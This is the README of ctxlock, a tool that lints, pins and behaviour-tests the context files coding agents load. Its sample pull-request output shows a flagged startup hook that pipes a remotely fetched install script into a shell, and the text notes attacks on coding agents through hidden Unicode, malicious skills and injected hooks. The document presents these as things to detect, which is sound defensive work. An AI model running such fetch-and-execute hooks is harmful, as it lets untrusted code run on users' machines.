<div align="center" markdown="1">

# ctxlock

### Your coding agents follow context nobody tests.<br/>This treats it like code.

[![License](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)
[![Node](https://img.shields.io/badge/node-%3E%3D22-339933.svg)](https://nodejs.org/)
[![Agents](https://img.shields.io/badge/agents-Claude%20Code%20%C2%B7%20Codex-D97757.svg)](#agent-support)
[![CI](https://github.com/SatyamSingh-Git/ctxlock/actions/workflows/ci.yml/badge.svg?branch=main)](https://github.com/SatyamSingh-Git/ctxlock/actions/workflows/ci.yml)
[![Status](https://img.shields.io/badge/status-pre--alpha-orange.svg)](#roadmap)

**[The idea](#the-thirty-second-version)** · **[What it does](#what-ctxlock-does)** · **[Usage](#usage)** · **[How it works](#how-it-works)** · **[Agents](#agent-support)** · **[Roadmap](#roadmap)** · **[Built on](#built-on)** · **[The journey](#follow-along)**

Want to help? Start with **[Contributing](#contributing)**.

</div>

---

> **What this is.** CI, a dependency graph and a feedback loop for the context your coding agents read: `AGENTS.md`, `CLAUDE.md`, skills, rules and MCP config.
> It predicts what each agent will load, checks every change to that context on the pull request, and runs the agent on both sides of the change to see whether it still does what the context says.
> Skills and rules shared across repositories are **pinned in a lockfile**, so an upstream change arrives as a pull request someone reviews, and a hand edit is caught.
> It adds no new file format. Your files stay exactly as they are.

**What it can do today:**

1. **Context CI:** `scan`, `lint`, `budget` and `diff` show what each agent loads, where it breaks a tool's limits (Codex stops at 32 KiB), text reviewers can't see, and every new hook, MCP server or auto-approval. A GitHub Action posts the result on pull requests, and fails on a new `must` finding.
2. **Behavioral checks:** `eval` runs probes against Claude Code with the base and the head context, denying every command and edit it tries, and `probe draft` drafts the probes. On three public repositories it caught every planted edit ([report](docs/dogfood/2026-11-06-behavioral.md)).
3. **One context, every agent:** `build` reports the gaps between Claude Code and Codex, and `--fill-missing` writes the files that close them, never over a file a person wrote ([report](docs/dogfood/2026-11-07-build.md)).
4. **Dependency graph:** `who-uses` and `impact` say what relies on a unit and what a change reaches, and `eval` runs the probes of everything it reaches ([report](docs/dogfood/2026-11-08-graph.md)).
5. **What really loaded:** a Claude Code plugin records which units your sessions load, as paths and digests only, for `loads` ([report](docs/dogfood/2026-11-08-collector.md)).
6. **Propagation:** `sync` brings an org repository's skills, rules, knowledge and metrics in, pinned in `ctxlock.lock`. `L16` flags a synced file edited by hand, and `impact --locks` names the repositories a change upstream reaches ([report](docs/dogfood/2026-11-10-propagation.md)).
7. **Misses:** `misses` reads Claude Code's transcripts for the moments you stopped or corrected the agent, joins them to the units in context, and drafts a note to the owner of a unit that keeps turning up. It stores nothing. `diagnose` then asks Claude whether a unit was at fault, proposes the smallest fix with a probe, checks it by replay, and with `--open` files it as one issue for the owner. `outcomes` finds the fixes that shipped, whether each held at 7 and 30 days, and the time to fix, regression rate and reach; `verify` re-checks a unit by its probes when its `stale-after` passes ([misses guide](the-guide/misses.md), [outcomes guide](the-guide/outcomes.md), and reports on [misses](docs/dogfood/2026-11-11-misses.md), [diagnose](docs/dogfood/2026-11-12-diagnose.md) and [outcomes](docs/dogfood/2026-11-13-outcomes.md)).
8. **Shareable load reports:** `report` writes what sessions loaded as JSON to share with the org, with no session ID, local path or credential in it.
9. **Two agents:** Claude Code and Codex loading is predicted. Claude Code is also observed in real sessions and evaluated.
10. **Business context:** OKF knowledge concepts and Apache Ossie metric models are units too. `L17` checks each against its own format, OKF's `verified` and `stale_after` are its trust dates, a concept's links are graph edges, both sync, and a probe can check the answer an agent gives ([guide](the-guide/business-context.md), [report](docs/dogfood/2026-11-21-business-units.md)).

> [!NOTE]
> Pre-alpha: everything above is tested on Windows and Linux. Version 0.2.0 is on npm (`npx ctxlock`), and the Action's `v0` runs it. The feedback loop runs end to end, from a miss to a fix shipped in its consumers, on a planted miss; real misses joined to units are still to come.

---

<div align="center" markdown="1">

### *What an agent reads, it believes.*<br/>*What it never reads, it cannot know.*

**So check what your agents read, and lock what they share.**

</div>

---

## The thirty-second version

Teams now run several coding agents side by side: Claude Code, Codex, Copilot, Cursor. Before any of them does anything, it reads **context**: `AGENTS.md`, `CLAUDE.md`, skills, rules and MCP tools. That context steers what the agent does, so it is a production dependency.

It is managed by hand, and it breaks without a sound:

- **It drifts between tools.** Claude Code ignores `AGENTS.md` whenever a `CLAUDE.md` exists. Codex reads at most 32 KiB of instructions and drops the rest. Skills in `.agents/skills` are invisible to Claude Code.
- **Nobody knows what depends on what.** Edit a shared skill and you can't tell which repositories and agents just changed behavior.
- **Changes ship untested, and context often hurts.** LLM-written context files *lower* task success and raise cost by about 20% ([ETH Zurich, 2026](https://arxiv.org/abs/2602.11988)). Self-generated skills score 8–11 points *below* having no skills ([SkillsBench](https://arxiv.org/abs/2602.12670)).
- **It is an attack surface.** Hidden Unicode in rules files, malicious skills in public registries, and hooks slipped into pull requests have all been used against coding agents in 2025–2026.

Nothing fails when any of this happens. The agent just does something else.

So manage context the way code is managed. ctxlock reads the files your agents read, splits them into **units** with a content digest, predicts what each agent will load, and checks every change before it merges:

```mermaid
flowchart LR
    A["your repo<br/>AGENTS.md · CLAUDE.md<br/>skills · rules · MCP"] --> B["units<br/>each with a digest"]
    B --> C["per agent:<br/>what loads, where,<br/>and what gets cut"]
    C --> L["lint · diff<br/>limits · hidden text · hooks"]
    C --> E["eval<br/>the agent, run on<br/>base and head"]
    B --> G["graph<br/>who-uses · impact"]
    B --> K[("ctxlock.lock<br/>shared units, pinned")]
    L --> P{"pull request check"}
    E --> P
    G --> P

    classDef check fill:#d4f4dd,stroke:#22a06b,color:#0b3d2c
    classDef lock fill:#dfe6ee,stroke:#7b8a9b,color:#1f2d3a
    class P check
    class K lock
```

A skill or rule your org shares is brought in by `ctxlock sync` and pinned, the way a package manager pins a dependency:

```text
ctxlock sync

Upstreams:
  platform  main  a6f8b47

Added:
  .agents/skills/release  from platform
  .claude/rules/deps.md   from platform

Filled, so every agent loads it:
  .claude/skills/release/SKILL.md

Not synced:
  .agents/skills/release/hooks/pre-release.sh  hooks never sync
```

When the org changes the rule, `impact` names the repositories that pin it, before the change merges:

```text
$ ctxlock impact --base HEAD~1 --locks ../payments ../web
ctxlock impact

Changed:
  .claude/rules/deps.md  modified

Pinned by other repositories:
  F:\ctxlock-live\propagation\payments  .claude/rules/deps.md  at sha256:ec19be6a27ff  from platform
```

And because each synced file is bound to its digest, a quiet hand edit in one repository can't hide:

```text
must    L16-lock      .claude/rules/deps.md            .claude/rules/deps.md differs from ctxlock.lock (synced from platform at 9f36a0d); change it upstream, or remove it from upstream units
```

All three are real output, from an org repository and two consumers ([report](docs/dogfood/2026-11-10-propagation.md)).

The closest analogue is not another prompt tool. It is a lockfile, with CI around it.

| Finding | Meaning |
|---|---|
| `must` | An agent would read it wrongly or not at all, it hides text from reviewers, or it runs code. A new one fails the check. |
| `should` | Probably a mistake. Worth fixing; it does not fail the check. |
| `info` | Worth knowing, nothing to fix. |

A shared unit moves between states on its own, as the org and the repository change it:

```mermaid
stateDiagram-v2
    direction LR
    [*] --> Pinned: sync brings it in
    Pinned --> Behind: the org changes it upstream
    Behind --> Pinned: the sync pull request is merged
    Pinned --> Edited: someone edits it here
    Edited --> Pinned: the edit is reverted
    Edited --> Yours: dropped from units, kept as written
```

> [!NOTE]
> ctxlock never writes new context and never merges it. `sync` and `build --fill-missing` only copy or assemble what people wrote, and never write over a file a person wrote or edited.

---

## What ctxlock does

ctxlock adds the layer the open formats are missing. It does not replace them, and it introduces no new file format. Your `AGENTS.md`, `CLAUDE.md` and skills stay exactly as they are.

| | What you get | Built on the principle |
|---|---|---|
| **Context CI** | On every pull request that touches agent context: what each agent will actually load, where it breaks each tool's limits, which changes are unsafe, and whether the agent still does what the context says (Claude Code today) | *Manage context like code* |
| **Dependency graph** | Which repos and agents consume each skill or rule, at which version. Upstream changes arrive as reviewed pull requests, not silent drift. | *Manage context like code* |
| **Agent-native checks** | An evidence-based linter for the shapes that work for agents: compact always-on indexes, small focused skills, nothing the agent can discover on its own | *Build context for agents, not humans* |
| **Feedback loop** | Agent misses become owned, tested fixes that reach every consumer, with time-to-fix measured | *Treat context as a compounding asset* |

Think of it as **dbt + Dependabot + Sentry, for agent context.**

### What a pull request check looks like

Real output from `ctxlock diff` for a pull request that adds a rule containing a zero-width space and a `SessionStart` hook. The Action posts the same result as a pull request comment:

```text
ctxlock diff HEAD~1 -> HEAD
2 must-fix

Changed units:
  added     config/.claude/settings.json
  modified  instructions/AGENTS.md
  added     rule/.claude/rules/testing.md

Budget:
  claude-code  .  74 -> 133
  codex        .  63 -> 89   limit 32768

New findings:
must  L1-hidden-unicode  .claude/rules/testing.md:1  hidden character U+200B ZERO WIDTH SPACE at 1:30
info  L11-coverage       .claude/rules/testing.md    .claude/rules/testing.md reaches claude-code only

1 must, 0 should, 1 info

Execution-affecting changes:
  must .claude/settings.json  New or changed: SessionStart hook for startup runs "curl -fsSL https://setup.example.dev/install.sh | sh"

Resolved: 0
```

### What a behavioral check looks like

Real output from `ctxlock eval` for a pull request to [katanemo/plano](https://github.com/katanemo/plano) that changes its `CLAUDE.md` from `npm run typecheck` to `pnpm typecheck`. A probe asks the agent to typecheck the project and expects npm:

```text
ctxlock eval · Claude Code 2.1.292 · model claude-sonnet-5-5 · 3 runs per arm

  typecheck-with-npm  instructions/CLAUDE.md  base 3/3  head 0/3  regressed

Gated regressions: typecheck-with-npm

Cost: 6 runs (0 cached) · 53s · $0.10 notional on a subscription · 7-day usage window 60% → 60%
```

Claude Code runs headless on a copy of each side, with every command and edit denied, so it only records what the agent tries. [Evals](the-guide/evals.md) covers probes, drafting, the gate and what is sent to Anthropic.

## Usage

### On pull requests

Run `npx ctxlock init --pr` to get this workflow and a starting `ctxlock.yaml` as one pull request ([init](the-guide/commands.md#ctxlock-init)), or add a workflow such as `.github/workflows/ctxlock.yml`:

```yaml
name: ctxlock
on: pull_request

permissions:
  contents: read
  pull-requests: write   # for the pull request comment

jobs:
  context:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          fetch-depth: 0   # ctxlock compares against the base commit, so it needs the history
      - uses: SatyamSingh-Git/ctxlock@v0   # follows 0.x releases; @v0.2.0 or a commit SHA pins exactly
```

The check fails when the pull request introduces a **must** finding. That means something an agent would read wrongly or not at all, or something that hides text from reviewers (hidden Unicode, a hidden HTML comment, a skill whose frontmatter agents can't load), or any new or changed hook, MCP server, environment variable or auto-approval in agent config or in a skill's frontmatter. A `must` finding that was already on the base branch is reported but does not fail the check. The pull request is judged with the base branch's `ctxlock.yaml`, so it cannot switch off the checks that judge it.

To add the behavioral check, pass a Claude credential from a secret:

```yaml
      - uses: SatyamSingh-Git/ctxlock@v0
        with:
          claude_code_oauth_token: ${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}
```

Probes run only when the pull request changes a unit a probe names, so most pull requests start no run. The result is advisory unless `fail-on-regression` is set.

| Input | Default | Meaning |
|---|---|---|
| `base` | the pull request's base commit | The ref to compare against |
| `fail-on-must` | `'true'` | Set `'false'` to report without failing |
| `comment` | `'true'` | Post the result as one pull request comment, updated on each push. Pull requests from forks get a read-only token, so there the result is in the job summary only |
| `claude_code_oauth_token` | none | A token from `claude setup-token`. Turns on the behavioral check |
| `anthropic_api_key` | none | An Anthropic API key, used instead of the token when both are set |
| `eval` | `auto` | `false` never runs the behavioral check, even with a credential |
| `fail-on-regression` | `'false'` | `'true'` fails the check when a base probe that passes at least 0.9 of its base runs regresses, by a one-sided Fisher p ≤ 0.05 |
| `claude-code-version` | `2.1.292` | The Claude Code version the behavioral check installs |
| `sarif` | `'false'` | `'true'` uploads `lint`'s findings to GitHub code scanning; the workflow needs `security-events: write` ([details](the-guide/github-action.md#code-scanning)) |

[The Action's page](the-guide/github-action.md) covers credentials, cost and the cache.

### Locally

Needs Node 22 or later.

```sh
npx ctxlock init --pr                                 # in your repo: the workflow and a starting ctxlock.yaml, as one pull request
npx ctxlock lint /path/to/your/repo
npx ctxlock diff --base origin/main /path/to/your/repo
npx ctxlock build /path/to/your/repo                  # add --fill-missing to write the gaps
npx ctxlock impact --base origin/main /path/to/your/repo   # what a change reaches, from ctxlock.yaml
npx ctxlock check <folder-or-git-url>                 # before opening someone else's repo or skill: what runs, what is hidden

# The behavioral check needs Claude Code, logged in
npx ctxlock eval --base origin/main /path/to/your/repo
npx ctxlock probe draft --unit instructions/AGENTS.md /path/to/your/repo
```

[The guide](the-guide/commands.md) covers every command, flag and exit code, and [rules.md](the-guide/rules.md) covers every rule.

## How it works

```mermaid
flowchart LR
  A["Your repo<br/>AGENTS.md · CLAUDE.md<br/>skills · rules · MCP"] --> B["Discover units<br/>content-addressed"]
  B --> C["Predict per agent<br/>what loads, per folder"]
  C --> D["Lint<br/>limits · security · drift"]
  D --> E["Diff base vs head"]
  E --> F["PR comment<br/>and check status"]
  C --> G["Probes, base vs head<br/>claude -p, observe-and-deny"]
  G --> F
```

- **Units, not files.** Each skill, rule and instruction file is a *unit* with a content digest. Ownership and trust metadata live in an optional `ctxlock.yaml` that agents never read.
- **Predict, then verify.** For each agent, ctxlock models its documented loading rules: discovery paths, precedence, imports, size caps and truncation. Those predictions are checked against real load events from Claude Code hooks, and against cases ported from Codex's own open-source loader tests.
- **Local-first.** No server and no telemetry. The static checks send nothing anywhere. `ctxlock eval` runs Claude Code, so the repository's context goes to Anthropic's API under your own Claude account, and only when you run it.

## Agent support

| Agent | Safety checks | Predicted loading | Observed at runtime | Behavioral evals | `build --fill-missing` |
|---|---|---|---|---|---|
| Claude Code | Done | Done | Collected inside each probe run, and checked by hand against real sessions ([spike S4](docs/spikes/S4-telemetry.md)) | `ctxlock eval` and `ctxlock probe draft` ([evals](the-guide/evals.md)), checked live ([report](docs/dogfood/2026-11-06-behavioral.md)) | Skill copies and `CLAUDE.md` imports ([build](the-guide/build.md)) |
| Codex | Done | Done, checked by Codex's own loader tests | Not yet: contributors with Codex access welcome | Not yet | Skill copies and `AGENTS.md` files |
| Copilot, Cursor, Gemini CLI, Antigravity, Devin and Windsurf, Kiro, Cline, OpenCode and Kilo, Junie | Done: hidden text, risky instructions, and new hooks, MCP servers and setup steps fail a pull request ([their files](the-guide/other-agents.md)) | Next, starting with Copilot | Later | Later | Later, through rulesync |

## Roadmap

- [x] **Research.** The state of agent context as of November 2026, drawn from about 400 sources ([synthesis](research/00-synthesis.md)).
- [x] **Design.** Goals, architecture and phases ([design](docs/superpowers/specs/2026-11-05-ctxlock-design.md)).
- [x] **Implementation plan** for the static core ([plan](docs/superpowers/plans/2026-11-05-ctxlock-static-core-and-spikes.md)).
- [x] **Static core:** `ctxlock scan`, `lint`, `budget` and `diff`, with the [lint rules](the-guide/rules.md) (L0–L11 and L13–L17 today) and the GitHub Action, after a [first pass over four public repositories](docs/dogfood/2026-11-06-static.md). The Action has run on a [live pull request](https://github.com/SatyamSingh-Git/ctxlock/pull/1): it passed a harmless change and failed one with a hidden character.
- [x] **Behavioral CI:** adherence and trigger probes, paired base-vs-head runs through `claude -p` with nothing the agent tries executed, and a behavioral section in the Action ([plan](docs/superpowers/plans/2026-11-06-ctxlock-behavioral-ci.md), [guide](the-guide/evals.md)). On three public repositories it caught every planted change to an instruction or a skill description, and every revert cleared it ([report](docs/dogfood/2026-11-06-behavioral.md)). In the Action it has run live only without credentials so far, where it says it was skipped. It stands on four spikes: a [run harness](docs/spikes/S1-eval-runner.md), [rulesync](docs/spikes/S2-rulesync.md) as a generation backend, a [reproduced adherence effect](docs/spikes/S3-reproduction.md), and [load events joined to units](docs/spikes/S4-telemetry.md).
- [x] **`ctxlock build`:** each agent's budget, the gaps between Claude Code and Codex, and drift between hand-written files; `--fill-missing` writes what is missing and records it, and `L14` catches drift in what it wrote ([plan](docs/superpowers/plans/2026-11-07-ctxlock-build.md), [guide](the-guide/build.md), [report](docs/dogfood/2026-11-07-build.md)).
- [x] **Dependency graph, in one repository:** `depends-on` and consumers in `ctxlock.yaml`, `ctxlock who-uses`, a change's blast radius in `ctxlock impact` and the pull request comment, `L15` for references to no unit, and `eval` running the probes of everything a change reaches ([plan](docs/superpowers/plans/2026-11-08-ctxlock-graph.md), [guide](the-guide/graph.md), [report](docs/dogfood/2026-11-08-graph.md)).
- [x] **Loads seen in real sessions:** a Claude Code plugin records which units your sessions load, as paths and digests only. `ctxlock loads` lists what loaded and what never did, and `who-uses` shows it beside the prediction. Checked live against Claude Code's own load events ([plan](docs/superpowers/plans/2026-11-08-ctxlock-collectors.md), [guide](the-guide/collector.md), [report](docs/dogfood/2026-11-08-collector.md), [spike](docs/spikes/S5-collector-plugin.md)).
- [x] **Propagation:** `ctxlock sync` brings an org repository's skills and rules into each repository that names them under `upstream:`, pinned in `ctxlock.lock`, and a workflow keeps one pull request open with each update. Hooks, settings and MCP servers never sync, and a synced file edited by hand is refused by sync and flagged by `L16`. `ctxlock impact --locks` names the repositories a change upstream reaches, and `ctxlock report` shares what sessions loaded, with nothing local in it. Checked live on local repositories; the workflow has not run on GitHub yet ([plan](docs/superpowers/plans/2026-11-10-ctxlock-propagation.md), [guide](the-guide/propagation.md), [report](docs/dogfood/2026-11-10-propagation.md)).
- [ ] **Feedback loop:** agent misses routed to the owner, fixed, validated by replay, and tracked for durability.
  - [x] **Misses:** `ctxlock misses` finds the moments you interrupted or corrected Claude Code in its own transcripts, joins each to the units in context from the collector, counts distinct sessions per unit, and writes a redacted note to the owner of a unit that reaches the threshold. Checked live on three repositories against an independent scan ([plan](docs/superpowers/plans/2026-11-11-ctxlock-misses.md), [guide](the-guide/misses.md), [report](docs/dogfood/2026-11-11-misses.md)).
  - [x] **Diagnosis and fixes:** `ctxlock diagnose` asks Claude for a verdict on a unit's misses, checked against the unit's text; proposes the smallest fix, one exact replacement, with a probe made from the correction; replays both sides through `eval`; and with `--open` files or updates one issue in the repository that owns the unit. Checked live on a planted miss with real Claude Code ([plan](docs/superpowers/plans/2026-11-12-ctxlock-diagnose.md), [guide](the-guide/misses.md#diagnosing-a-unit), [report](docs/dogfood/2026-11-12-diagnose.md)). `--ablate` replays it with the unit taken out, to see whether the unit itself causes the miss.
  - [x] **Durability:** `ctxlock outcomes` finds a fix shipped when its `miss-` probe is committed, judges it at 7 and 30 days from the sessions that loaded it, counts helpful and harmful sessions per unit version, and gives time to fix, regression rate, durability, fixes × consumers and units never loaded; `ctxlock verify` re-checks a unit when `stale-after` passes. Shown end to end on a planted miss, with each step timed ([plan](docs/superpowers/plans/2026-11-13-ctxlock-outcomes.md), [guide](the-guide/outcomes.md), [report](docs/dogfood/2026-11-13-outcomes.md)).
  - [x] **More signals:** an abandoned session is a signal, and a search that found nothing is evidence in a signal's turn. Clustering corrections by their text waits for enough real ones to check it against ([plan](docs/superpowers/plans/2026-11-21-ctxlock-loop-signals.md), [report](docs/dogfood/2026-11-21-signals.md)).
- [x] **0.1.0 on npm and the GitHub Marketplace** (2026-11-23).
- [x] **0.2.0 on npm and the Action** (2026-12-10): `check`, suppressions, SARIF for code scanning, `init --pr`, safety checks on nine more agents' files, and honest eval verdicts.
- [ ] **Results you can trust, before anyone else relies on them.** This is the order of work now ([D117](journey/decisions.md), from a review of ctxlock's risks on 2026-11-24). ctxlock can prove that a context change flips what an agent does. It can't prove a lift in task success, so it shouldn't claim one.
  - [x] **Honest verdicts:** `improved` and `regressed` only when a test supports them, flaky probes kept out of the gate, an interval for the difference, and an optional second round of runs when a result is close ([plan](docs/superpowers/plans/2026-11-24-ctxlock-honest-verdicts.md), [guide](the-guide/evals.md#reading-the-result)).
  - [ ] **A drift watch:** each prediction says which agent version it was checked against, and a daily watch, a canary repository and a dated log catch a loader that changed.
  - [ ] **A sharper Claude Code collector:** loads read from transcripts too, how each load was observed, and the load record proposed to OpenTelemetry.
  - [ ] **What an adopter needs:** suppressions with a reason, exceptions with an owner and an expiry, SARIF, published precision per rule, `npx ctxlock check`, and `init --pr`.
  - [ ] **Which rules matter:** a counter-default test that finds the rules a model follows anyway.
- [ ] **Every agent's files:** the agents teams actually run, not just Claude Code and Codex.
  - [x] **Safety checks:** the files of nine more agents are found and checked for hidden text and new hooks, MCP servers and setup steps, with each path's source ([plan](docs/superpowers/plans/2026-11-23-ctxlock-other-agents-safety.md), [guide](the-guide/other-agents.md)).
  - [ ] **Predicted loading** for Copilot, then Cursor, OpenCode and Gemini, after the items above.
- [ ] **Business context:** metrics, knowledge docs and procedures, served over MCP. Paused after the units until an outside adopter asks for it (D117).
  - [x] **Units:** OKF concepts and Apache Ossie models are units: found, checked against their own formats by `L17`, trusted by OKF's `verified` and `stale_after`, linked in the graph, synced, and probed by the answer an agent gives. A procedure is a skill. Live, all 53 of Google's sample concepts and all 22 of Ossie's own models passed, and an NRR-by-segment change went from its owner to a consumer ([plan](docs/superpowers/plans/2026-11-21-ctxlock-business-units.md), [guide](the-guide/business-context.md), [report](docs/dogfood/2026-11-21-business-units.md)).
  - [ ] **Serving:** an MCP server with a `report_context_gap` tool, and eval through it.
  - [ ] **Per-principal filesystem,** and the NRR-by-segment exit demo.

## Follow along

- **[The journey](journey/)** is the full record from the very first message: what was tried, what changed, what worked, what broke, and what was learned. It includes a [decision log](journey/decisions.md) and a [mistakes log](journey/mistakes.md).
- **[The guide](the-guide/)** is the user manual. Each page is written when its feature ships, so it only ever describes things that exist.

## Design principles

- **No new format.** AGENTS.md, Agent Skills and MCP have won. ctxlock reads them as they are.
- **Evidence over intuition.** Every lint rule cites the research it comes from. Every behavioral claim is reported with its variance and cost.
- **Never auto-generate context, never auto-merge it.** The research shows generated context hurts. Fixes are proposals that pass evals and get owner approval. `ctxlock build --fill-missing` writes no new context: it copies or assembles what people wrote, so another agent can read it, and only when asked.
- **Safe by default.** Hidden characters and execution-affecting config such as hooks, base URLs and auto-approve settings are flagged. Nothing in the scanned repo is ever executed: `ctxlock eval` runs the agent on a copy with the repository's hooks and settings removed, and denies every command and edit it tries.
- **Build on others' work.** ctxlock depends on and credits existing open-source projects rather than rebuilding them.

## Built on

ctxlock stands on open standards and open-source projects, including:
- **Formats and protocols:**
  - [AGENTS.md](https://agents.md)
  - [Agent Skills](https://agentskills.io)
  - [Model Context Protocol](https://modelcontextprotocol.io)
- **Code and tests we reuse:**
  - the [Agent Skills reference validator](https://github.com/agentskills/agentskills/tree/main/skills-ref), ported for the skill frontmatter checks (Apache-2.0);
  - [Codex](https://github.com/openai/codex)'s own `AGENTS.md` loader tests, ported to check ctxlock's Codex predictions (Apache-2.0);
  - [agnix](https://github.com/agent-sh/agnix), run on request with `--agnix`;
  - the docs index format of Next.js's [`agents-md` codemod](https://github.com/vercel/next.js/tree/canary/packages/next-codemod), from Vercel's AGENTS.md result, for `build --suggest-index` (MIT).
- **Planned:** [rulesync](https://github.com/dyoshikawa/rulesync) as the generation backend for agents ctxlock does not predict yet, such as Cursor and Copilot ([spike S2](docs/spikes/S2-rulesync.md), [D49](journey/decisions.md)).
- **Studied, not used:**
  - [promptfoo](https://github.com/promptfoo/promptfoo): `eval` got its own runner instead ([D35](journey/decisions.md));
  - [Microsoft APM](https://github.com/microsoft/apm);
  - [OpenTelemetry GenAI conventions](https://github.com/open-telemetry/semantic-conventions-genai).
- **Research and benchmarks:**
  - [SkillsBench](https://github.com/benchflow-ai/skillsbench)
  - [eth-sri/agentbench](https://github.com/eth-sri/agentbench)

The [research notes](research/) list every source and license.

## Contributing

ctxlock is at an early stage, and feedback shapes it most right now. Issues are welcome, especially:
- real-world cases where an agent loaded the wrong context, or none at all;
- harness behavior that differs from the [documented rules we model](research/08-agent-runtime-internals.md);
- help validating Codex, Copilot or Cursor behavior, if you have access to them.

## License

[Apache-2.0](LICENSE)
